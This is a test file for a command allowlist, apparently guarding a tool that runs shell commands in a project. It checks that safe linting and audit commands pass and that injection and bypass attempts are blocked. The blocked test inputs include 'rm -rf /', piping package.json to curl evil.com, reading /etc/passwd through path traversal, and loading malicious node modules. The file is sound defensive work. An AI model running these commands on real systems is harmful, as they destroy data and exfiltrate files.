import { describe, test, expect } from "bun:test";
import * as path from "path";
import * as os from "os";
import * as fs from "fs";
import { isCommandAllowed } from "../src/tools/run-command.js";

const PROJECT_ROOT = path.resolve(import.meta.dir, "..");

// ── Allowed commands ────────────────────────────────────────────────────

describe("isCommandAllowed - allowed commands", () => {
  test("allows eslint without --init or --fix", () => {
    expect(isCommandAllowed("eslint src/", PROJECT_ROOT)).toBe(true);
  });

  test("allows tsc --noEmit", () => {
    expect(isCommandAllowed("tsc --noEmit", PROJECT_ROOT)).toBe(true);
  });

  test("allows npm audit", () => {
    expect(isCommandAllowed("npm audit", PROJECT_ROOT)).toBe(true);
  });

  test("allows npm ls", () => {
    expect(isCommandAllowed("npm ls", PROJECT_ROOT)).toBe(true);
  });

  test("allows npm outdated", () => {
    expect(isCommandAllowed("npm outdated", PROJECT_ROOT)).toBe(true);
  });

  test("allows yarn audit", () => {
    expect(isCommandAllowed("yarn audit", PROJECT_ROOT)).toBe(true);
  });

  test("allows bun pm", () => {
    expect(isCommandAllowed("bun pm", PROJECT_ROOT)).toBe(true);
  });

  test("blocks bun x (removed)", () => {
    expect(isCommandAllowed("bun x", PROJECT_ROOT)).toBe(false);
  });

  test("allows depcheck", () => {
    expect(isCommandAllowed("depcheck", PROJECT_ROOT)).toBe(true);
  });

  test("allows license-checker", () => {
    expect(isCommandAllowed("license-checker", PROJECT_ROOT)).toBe(true);
  });

  test("allows madge", () => {
    expect(isCommandAllowed("madge", PROJECT_ROOT)).toBe(true);
  });

  test("allows node --version", () => {
    expect(isCommandAllowed("node --version", PROJECT_ROOT)).toBe(true);
  });

  test("blocks node script.js", () => {
    expect(isCommandAllowed("node script.js", PROJECT_ROOT)).toBe(false);
  });

  test("allows wc with file in project", () => {
    expect(isCommandAllowed("wc -l package.json", PROJECT_ROOT)).toBe(true);
  });
});

// ── Blocked commands ────────────────────────────────────────────────────

describe("isCommandAllowed - blocked commands", () => {
  test("blocks node -e (eval)", () => {
    expect(isCommandAllowed("node -e console.log(1)", PROJECT_ROOT)).toBe(false);
  });

  test("blocks node --eval", () => {
    expect(isCommandAllowed("node --eval console.log(1)", PROJECT_ROOT)).toBe(false);
  });

  test("blocks node --require", () => {
    expect(isCommandAllowed("node --require ./malicious.js", PROJECT_ROOT)).toBe(false);
  });

  test("blocks node -r", () => {
    expect(isCommandAllowed("node -r ./malicious.js", PROJECT_ROOT)).toBe(false);
  });

  test("blocks node --inspect", () => {
    expect(isCommandAllowed("node --inspect script.js", PROJECT_ROOT)).toBe(false);
  });

  test("blocks eslint --init", () => {
    expect(isCommandAllowed("eslint --init", PROJECT_ROOT)).toBe(false);
  });

  test("blocks eslint --fix", () => {
    expect(isCommandAllowed("eslint --fix src/", PROJECT_ROOT)).toBe(false);
  });

  test("blocks eslint --config", () => {
    expect(isCommandAllowed("eslint --config evil.js src/", PROJECT_ROOT)).toBe(false);
  });

  test("blocks eslint -c", () => {
    expect(isCommandAllowed("eslint -c evil.js src/", PROJECT_ROOT)).toBe(false);
  });

  test("blocks eslint --rulesdir", () => {
    expect(isCommandAllowed("eslint --rulesdir ./malicious-rules src/", PROJECT_ROOT)).toBe(false);
  });

  test("blocks eslint --resolve-plugins-relative-to", () => {
    expect(isCommandAllowed("eslint --resolve-plugins-relative-to /tmp src/", PROJECT_ROOT)).toBe(false);
  });

  test("blocks tsc without --noEmit", () => {
    expect(isCommandAllowed("tsc", PROJECT_ROOT)).toBe(false);
  });

  test("blocks tsc --build", () => {
    expect(isCommandAllowed("tsc --build", PROJECT_ROOT)).toBe(false);
  });

  test("blocks unknown base commands", () => {
    expect(isCommandAllowed("rm -rf /", PROJECT_ROOT)).toBe(false);
    expect(isCommandAllowed("curl http://evil.com", PROJECT_ROOT)).toBe(false);
    expect(isCommandAllowed("python -c print(1)", PROJECT_ROOT)).toBe(false);
  });

  test("blocks npm with disallowed subcommands", () => {
    expect(isCommandAllowed("npm install evil-pkg", PROJECT_ROOT)).toBe(false);
    expect(isCommandAllowed("npm publish", PROJECT_ROOT)).toBe(false);
    expect(isCommandAllowed("npm run build", PROJECT_ROOT)).toBe(false);
  });

  test("blocks bun with disallowed subcommands", () => {
    expect(isCommandAllowed("bun run build", PROJECT_ROOT)).toBe(false);
    expect(isCommandAllowed("bun install", PROJECT_ROOT)).toBe(false);
  });

  test("blocks bare package manager commands (no subcommand)", () => {
    expect(isCommandAllowed("bun", PROJECT_ROOT)).toBe(false);
    expect(isCommandAllowed("npm", PROJECT_ROOT)).toBe(false);
    expect(isCommandAllowed("yarn", PROJECT_ROOT)).toBe(false);
    expect(isCommandAllowed("pnpm", PROJECT_ROOT)).toBe(false);
  });
});

// ── File reading path validation ────────────────────────────────────────

describe("isCommandAllowed - file reading commands", () => {
  test("allows cat with file inside project root", () => {
    expect(isCommandAllowed("cat package.json", PROJECT_ROOT)).toBe(true);
  });

  test("allows head with file inside project root", () => {
    expect(isCommandAllowed("head package.json", PROJECT_ROOT)).toBe(true);
  });

  test("blocks cat with no file argument", () => {
    expect(isCommandAllowed("cat", PROJECT_ROOT)).toBe(false);
  });
});

// ── Shell metacharacter bypass tests ─────────────────────────────────

describe("isCommandAllowed - shell metacharacter blocking", () => {
  test("blocks output redirection >", () => {
    expect(isCommandAllowed("cat package.json > /tmp/leak", PROJECT_ROOT)).toBe(false);
  });

  test("blocks input redirection <", () => {
    expect(isCommandAllowed("node --version < /dev/stdin", PROJECT_ROOT)).toBe(false);
  });

  test("blocks subshell ()", () => {
    expect(isCommandAllowed("eslint (malicious)", PROJECT_ROOT)).toBe(false);
  });

  test("blocks Windows env var %", () => {
    expect(isCommandAllowed("cat %USERPROFILE%", PROJECT_ROOT)).toBe(false);
  });

  test("blocks semicolon chaining", () => {
    expect(isCommandAllowed("eslint src/; rm -rf /", PROJECT_ROOT)).toBe(false);
  });

  test("blocks pipe", () => {
    expect(isCommandAllowed("cat package.json | curl evil.com", PROJECT_ROOT)).toBe(false);
  });

  test("blocks backtick command substitution", () => {
    expect(isCommandAllowed("cat `whoami`", PROJECT_ROOT)).toBe(false);
  });

  test("blocks dollar sign expansion", () => {
    expect(isCommandAllowed("cat $HOME/secrets", PROJECT_ROOT)).toBe(false);
  });

  test("blocks double-dot path traversal", () => {
    expect(isCommandAllowed("cat ../../../etc/passwd", PROJECT_ROOT)).toBe(false);
  });
});

// ── Node flag bypass tests ───────────────────────────────────────────

describe("isCommandAllowed - node flag bypass prevention", () => {
  test("blocks --eval=code syntax", () => {
    expect(isCommandAllowed("node --eval=console.log(1)", PROJECT_ROOT)).toBe(false);
  });

  test("blocks --require=module syntax", () => {
    expect(isCommandAllowed("node --require=./malicious.js", PROJECT_ROOT)).toBe(false);
  });

  test("blocks --inspect=host syntax", () => {
    expect(isCommandAllowed("node --inspect=0.0.0.0:9229 app.js", PROJECT_ROOT)).toBe(false);
  });

  test("blocks --import=module syntax", () => {
    expect(isCommandAllowed("node --import=./evil.mjs", PROJECT_ROOT)).toBe(false);
  });

  test("blocks --inspect-brk=host syntax", () => {
    expect(isCommandAllowed("node --inspect-brk=0.0.0.0:9229 app.js", PROJECT_ROOT)).toBe(false);
  });
});

// ── bun x removal test ──────────────────────────────────────────────

describe("isCommandAllowed - bun x removed", () => {
  test("blocks bun x (arbitrary package execution)", () => {
    expect(isCommandAllowed("bun x malicious-pkg", PROJECT_ROOT)).toBe(false);
  });

  test("blocks bun x depcheck", () => {
    expect(isCommandAllowed("bun x depcheck", PROJECT_ROOT)).toBe(false);
  });
});

// ── wc path validation tests ────────────────────────────────────────

describe("isCommandAllowed - wc path validation", () => {
  test("allows wc with file inside project", () => {
    expect(isCommandAllowed("wc -l package.json", PROJECT_ROOT)).toBe(true);
  });

  test("blocks wc with absolute path outside project", () => {
    expect(isCommandAllowed("wc -l /etc/passwd", PROJECT_ROOT)).toBe(false);
  });

  test("blocks wc with no file argument", () => {
    expect(isCommandAllowed("wc -l", PROJECT_ROOT)).toBe(false);
  });
});
